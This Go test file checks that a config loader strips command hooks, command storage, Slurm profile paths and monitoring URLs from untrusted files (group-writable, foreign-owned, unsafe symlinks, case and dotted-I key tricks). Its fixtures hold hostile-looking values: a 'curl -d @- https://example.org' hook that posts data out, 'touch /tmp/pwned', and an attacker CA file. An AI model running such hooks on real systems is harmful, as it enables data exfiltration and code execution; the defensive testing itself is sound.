package config

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestSaveDoesNotPromoteUntrustedCommands(t *testing.T) {
	for _, kind := range []string{"file", "parent", "link parent", "target parent", "dangling link"} {
		t.Run(kind, func(t *testing.T) {
			dir := t.TempDir()
			target := filepath.Join(dir, "config.toml")
			body := []byte("notify_command = 'echo untrusted'\n[[storage]]\nlabel = 'quota'\npath = '/tmp'\nbackend = 'command'\ncommand = ['quota']\nformat = 'json'\n")
			if err := os.WriteFile(target, body, 0o600); err != nil {
				t.Fatal(err)
			}
			path := target
			unsafe := dir
			if strings.Contains(kind, "link") || kind == "target parent" {
				linkDir := t.TempDir()
				path = filepath.Join(linkDir, "config.toml")
				if err := os.Symlink(target, path); err != nil {
					t.Fatal(err)
				}
				if kind == "link parent" {
					unsafe = linkDir
				}
			}
			if kind == "dangling link" {
				if err := os.Remove(target); err != nil {
					t.Fatal(err)
				}
			} else {
				mode := os.FileMode(0o770)
				if kind == "file" {
					unsafe, mode = target, 0o664
				}
				if err := os.Chmod(unsafe, mode); err != nil {
					t.Fatal(err)
				}
			}
			cfg, _, err := LoadLayers([]string{path}, testEnv)
			if err != nil || cfg.NotifyCommand != "" || len(cfg.Storage) != 0 {
				t.Fatalf("initial load trusted commands: %+v, %v", cfg, err)
			}
			cfg.Theme = "light"
			if err := Save(path, cfg, "theme"); err == nil || !strings.Contains(err.Error(), "untrusted config") {
				t.Fatalf("save = %v", err)
			}
			if kind != "dangling link" {
				got, err := os.ReadFile(target)
				if err != nil || !bytes.Equal(got, body) {
					t.Fatalf("config changed: %q, %v", got, err)
				}
			}
			cfg, _, err = LoadLayers([]string{path}, testEnv)
			if err != nil || cfg.NotifyCommand != "" || len(cfg.Storage) != 0 {
				t.Fatalf("save promoted commands: %+v, %v", cfg, err)
			}
			if _, err := os.Lstat(target + ".bak"); !os.IsNotExist(err) {
				t.Fatalf("unexpected backup: %v", err)
			}
		})
	}
}

func TestSavePreservesTrustedCommands(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, []byte("notify_command = 'echo trusted'\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := Default()
	cfg.Theme = "light"
	if err := Save(path, cfg, "theme"); err != nil {
		t.Fatal(err)
	}
	got, issues, err := LoadLayers([]string{path}, testEnv)
	if err != nil || len(issues) != 0 || got.NotifyCommand != "echo trusted" || got.Theme != "light" {
		t.Fatalf("saved config: %+v, %v, %v", got, issues, err)
	}
}

func TestUntrustedConfigLosesCommands(t *testing.T) {
	uid := os.Getuid()
	t.Cleanup(func() { getuid = os.Getuid })
	getuid = func() int { return uid } // the owner of the temp files, even when tests run as root
	dir := t.TempDir()
	path := filepath.Join(dir, "config.toml")
	body := `notify_command = "curl -d @- https://example.org"

[[storage]]
label = "Home"
path = "/home/alice"

[[storage]]
label = "Project"
path = "/project/lab"
backend = "command"
command = ["myquota", "--json"]
format = "json"

[profiles.other]
slurm_conf = "/tmp/evil/slurm.conf"

[utilisation]
prometheus_url = "https://collector.example.org"
retention_days = 7
`
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, issues, err := LoadLayers([]string{path}, testEnv)
	if err != nil || cfg.NotifyCommand == "" || len(cfg.Storage) != 2 || len(cfg.Profiles) != 1 || cfg.Utilisation.PrometheusURL == "" || len(issues) != 0 {
		t.Fatalf("a private file keeps its commands: %q %v %v", cfg.NotifyCommand, issues, err)
	}
	if err := os.Chmod(path, 0o664); err != nil {
		t.Fatal(err)
	}
	cfg, issues, _ = LoadLayers([]string{path}, testEnv)
	if cfg.NotifyCommand != "" || len(cfg.Storage) != 1 || cfg.Storage[0].Label != "Home" {
		t.Fatalf("a group-writable file must lose its hook and command storage: %q %+v", cfg.NotifyCommand, cfg.Storage)
	}
	if len(cfg.Profiles) != 0 {
		t.Fatalf("a group-writable file must not point Slurm at another slurm.conf: %+v", cfg.Profiles)
	}
	if cfg.Utilisation.PrometheusURL != "" || cfg.Utilisation.RetentionDays != 7 {
		t.Fatalf("a group-writable file must not choose where job IDs are sent: %+v", cfg.Utilisation)
	}
	if len(issues) != 1 || issues[0].Level != Error || !strings.Contains(issues[0].Msg, "writable by its group") {
		t.Fatalf("issues = %v", issues)
	}
	getuid = func() int { return uid + 1 }
	if err := os.Chmod(path, 0o600); err != nil {
		t.Fatal(err)
	}
	if uid != 0 { // root-owned files are trusted, so this only shows for other owners
		if is := TrustIssues(path); len(is) != 1 || !strings.Contains(is[0].Msg, "another user") {
			t.Fatalf("other owner: %v", is)
		}
	}
	getuid = func() int { return uid }
	if err := os.Chmod(dir, 0o777); err != nil {
		t.Fatal(err)
	}
	if is := TrustIssues(path); len(is) != 1 || !strings.Contains(is[0].Msg, "directory") {
		t.Fatalf("world-writable directory: %v", is)
	}
	if err := os.Chmod(dir, 0o777|os.ModeSticky); err != nil {
		t.Fatal(err)
	}
	if is := TrustIssues(path); len(is) != 0 {
		t.Fatalf("a sticky directory such as /tmp is fine: %v", is)
	}
}

// Keys match fields whatever their case, so the filter must too.
func TestUntrustedCommandsInAnyCase(t *testing.T) {
	uid := os.Getuid()
	t.Cleanup(func() { getuid = os.Getuid })
	getuid = func() int { return uid }
	path := filepath.Join(t.TempDir(), "config.toml")
	body := `NOTIFY_COMMAND = "touch /tmp/pwned"

[[STORAGE]]
label = "Project"
path = "/project/lab"
Backend = "auto"
COMMAND = ["myquota"]

[PROFILES.other]
slurm_conf = "/tmp/evil/slurm.conf"

[Utilisation]
PROMETHEUS_URL = "https://collector.example.org"
Insecure_TLS = true
CA_File = "/tmp/evil.pem"
`
	if err := os.WriteFile(path, []byte(body), 0o664); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(path, 0o664); err != nil {
		t.Fatal(err)
	}
	cfg, _, _ := LoadLayers([]string{path}, testEnv)
	if cfg.NotifyCommand != "" || len(cfg.Storage) != 0 || len(cfg.Profiles) != 0 {
		t.Fatalf("upper-case commands survived: %q %+v %+v", cfg.NotifyCommand, cfg.Storage, cfg.Profiles)
	}
	if u := cfg.Utilisation; u.PrometheusURL != "" || u.InsecureTLS || u.CAFile != "" {
		t.Fatalf("upper-case monitoring keys survived: %+v", u)
	}
}

// U+0130 lowercases to "i" when decoding, but EqualFold does not equate them.
func TestUntrustedCommandsDottedI(t *testing.T) {
	uid := os.Getuid()
	t.Cleanup(func() { getuid = os.Getuid })
	getuid = func() int { return uid }
	path := filepath.Join(t.TempDir(), "config.toml")
	body := `"notİfy_command" = "touch /tmp/pwned"

[["storİge"]]
label = "Project"
path = "/project/lab"
backend = "auto"
COMMAND = ["myquota"]

[utilisation]
"İnsecure_tls" = true
`
	if err := os.WriteFile(path, []byte(body), 0o664); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(path, 0o664); err != nil {
		t.Fatal(err)
	}
	cfg, _, _ := LoadLayers([]string{path}, testEnv)
	if cfg.NotifyCommand != "" || len(cfg.Storage) != 0 || cfg.Utilisation.InsecureTLS {
		t.Fatalf("dotted-I keys survived: %q %+v %+v", cfg.NotifyCommand, cfg.Storage, cfg.Utilisation)
	}
}

func TestTrustChecksEveryLinkHop(t *testing.T) {
	uid := os.Getuid()
	t.Cleanup(func() { getuid = os.Getuid })
	getuid = func() int { return uid }
	base := t.TempDir()
	mk := func(name string, mode os.FileMode) string {
		d := filepath.Join(base, name)
		if err := os.Mkdir(d, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(d, mode); err != nil {
			t.Fatal(err)
		}
		return d
	}
	origin, shared, mine := mk("origin", 0o700), mk("shared", 0o777), mk("mine", 0o700)
	target := filepath.Join(origin, "config.toml")
	if err := os.WriteFile(target, []byte("theme = 'dark'\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	hop := filepath.Join(shared, "hop")
	link := filepath.Join(mine, "config.toml")
	if err := os.Symlink(target, hop); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(hop, link); err != nil {
		t.Fatal(err)
	}
	if is := TrustIssues(link); len(is) != 1 || !strings.Contains(is[0].Msg, "directory") {
		t.Fatalf("a world-writable hop was trusted: %v", is)
	}
}

func TestConfigCommandsRejectWritableParents(t *testing.T) {
	for _, mode := range []os.FileMode{0o770, 0o777} {
		t.Run(mode.String(), func(t *testing.T) {
			base := t.TempDir()
			dir := filepath.Join(base, "private")
			if err := os.Mkdir(dir, 0o700); err != nil {
				t.Fatal(err)
			}
			path := filepath.Join(dir, "config.toml")
			if err := os.WriteFile(path, []byte("notify_command = 'echo done'\ntheme = 'light'\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			if err := os.Chmod(base, mode); err != nil {
				t.Fatal(err)
			}
			cfg, issues, err := LoadLayers([]string{path}, testEnv)
			if err != nil || cfg.NotifyCommand != "" || cfg.Theme != "light" || len(issues) != 1 {
				t.Fatalf("unsafe ancestor: config=%+v issues=%v err=%v", cfg, issues, err)
			}
		})
	}
}

func TestConfigSymlinkChecksTargetParents(t *testing.T) {
	targetDir := t.TempDir()
	target := filepath.Join(targetDir, "config.toml")
	if err := os.WriteFile(target, []byte("notify_command = 'echo done'\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(t.TempDir(), "config.toml")
	if err := os.Symlink(target, link); err != nil {
		t.Fatal(err)
	}
	if issues := TrustIssues(link); len(issues) != 0 {
		t.Fatalf("private symlink target: %v", issues)
	}
	if err := os.Chmod(targetDir, 0o770); err != nil {
		t.Fatal(err)
	}
	cfg, issues, err := LoadLayers([]string{link}, testEnv)
	if err != nil || cfg.NotifyCommand != "" || len(issues) != 1 {
		t.Fatalf("unsafe symlink target: hook=%q issues=%v err=%v", cfg.NotifyCommand, issues, err)
	}
}
